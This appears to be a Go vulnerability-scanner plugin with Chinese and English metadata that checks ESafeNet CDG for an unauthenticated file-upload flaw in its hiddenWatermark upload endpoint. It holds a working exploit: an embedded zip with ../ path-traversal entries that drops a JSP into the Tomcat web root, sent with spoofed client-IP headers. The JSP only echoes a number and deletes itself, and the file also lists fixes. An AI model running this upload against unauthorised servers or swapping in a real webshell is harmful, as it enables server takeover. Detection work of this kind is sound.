//go:build ignore

// @meta:Name=亿赛通电子文档安全管理系统 hiddenWatermark 接口任意文件上传漏洞
// @meta:Level=critical
// @meta:CVEId=
// @meta:Description=亿赛通电子文档安全管理系统的 /CDGServer3/hiddenWatermark/uploadFile 接口在未认证情况下接收 zip 压缩包并直接解压，未校验条目内的 ../ 路径穿越，攻击者可把文件写入任意目录（写入 Tomcat webapps/ROOT 可获得 webshell 执行权限）。
// @meta:Description+=本 POC 上传一个通过 ../ 路径穿越写入 webapps/ROOT 的 uuidc251.jsp（仅计算打印 42965*40230 并自删除），随后访问该 JSP 验证回显确认漏洞。
// @meta:Solution=升级亿赛通系统至官方最新补丁版本；限制 /CDGServer3/hiddenWatermark/uploadFile 的外部访问；对解压逻辑增加路径归一化校验并排查 web 目录已落地的可疑文件。
// @meta:Lang=java
// @meta:Tags=fileupload
// @meta:Confidence=90
// @meta:TestDepth=single-domain
// @meta:DefaultLanguage=cn
// @meta:Name.en=ESafeNet CDG hiddenWatermark Arbitrary File Upload
// @meta:Description.en=The /CDGServer3/hiddenWatermark/uploadFile endpoint of ESafeNet CDG accepts a zip archive and extracts it without authentication, without validating ../ entries in the archive, allowing file writes to arbitrary paths (writing to Tomcat webapps/ROOT yields webshell execution).
// @meta:Description.en+=This POC uploads a zip containing uuidc251.jsp (which only prints 42965*40230 and deletes itself) via ../ traversal into webapps/ROOT, then requests the JSP to confirm via the echoed value.
// @meta:Solution.en=Upgrade ESafeNet CDG to the latest official patch; restrict external access to /CDGServer3/hiddenWatermark/uploadFile; add path normalization checks to the extraction logic and audit web directories for suspicious files.

package main

import (
	"strings"

	"scan"
)

// zipPayload 为利用 zip 条目 "../" 路径穿越写入 Tomcat webapps/ROOT 的压缩包（内含 uuidc251.jsp，访问后自删除），Base64 携带、运行时还原为字节串
const zipPayload = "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"

func baseURL(raw string) string {
	scheme := scan.URLScheme(raw)
	hp := scan.RegexExtract(raw, "^[a-zA-Z][a-zA-Z0-9+.-]*://([^/?#]+)")
	if hp == "" {
		return ""
	}
	return scheme + "://" + hp
}

func main() {
	base := baseURL(scan.Flow.URL)
	if base == "" {
		return
	}
	zip := scan.Base64Decode(zipPayload)
	if len(zip) == 0 {
		return
	}
	boundary := "----WebKitFormBoundary3lm0J8uEuFHxy191"
	body := "--" + boundary + "\r\n" +
		"Content-Disposition: form-data; name=\"doc\"; filename=\"jskdjks.zip\"\r\n" +
		"Content-Type: application/zip\r\n\r\n" +
		zip + "\r\n" +
		"--" + boundary + "--\r\n"
	resp := scan.HTTP("POST", base+"/CDGServer3/hiddenWatermark/uploadFile", map[string]string{
		"Content-Type":     "multipart/form-data; boundary=" + boundary,
		"Origin":           "null",
		"User-Agent":       "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/96.0.4664.93 Safari/537.36",
		"X-Forwarded-For":  "127.0.0.1",
		"X-Originating-Ip": "127.0.0.1",
		"X-Remote-Ip":      "127.0.0.1",
		"X-Remote-Addr":    "127.0.0.1",
	}, body)
	if resp.StatusCode == 0 {
		return
	}
	// 上传的 JSP 仅计算打印 42965*40230 并自删除，访问验证回显
	resp2 := scan.HTTP("GET", base+"/uuidc251.jsp", map[string]string{
		"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/96.0.4664.93 Safari/537.36",
	}, "")
	if resp2.StatusCode == 200 && strings.Contains(resp2.Body, "1728481950") {
		scan.Report(scan.VulnFinding{
			Name:     "亿赛通电子文档安全管理系统 hiddenWatermark 接口任意文件上传漏洞",
			Detail:   "亿赛通电子文档安全管理系统的 /CDGServer3/hiddenWatermark/uploadFile 接口在未认证情况下接收 zip 压缩包并直接解压，未校验条目内的 ../ 路径穿越，攻击者可把文件写入任意目录（写入 Tomcat webapps/ROOT 可获得 webshell 执行权限）。",
			Evidence: "POST /CDGServer3/hiddenWatermark/uploadFile 上传含 ../ 路径穿越条目的 zip 写入 webapps/ROOT/uuidc251.jsp，GET /uuidc251.jsp 回显 1728481950（该 JSP 访问后自删除）",
			Level:    "critical",
			URL:      resp2.URL,
		})
	}
}
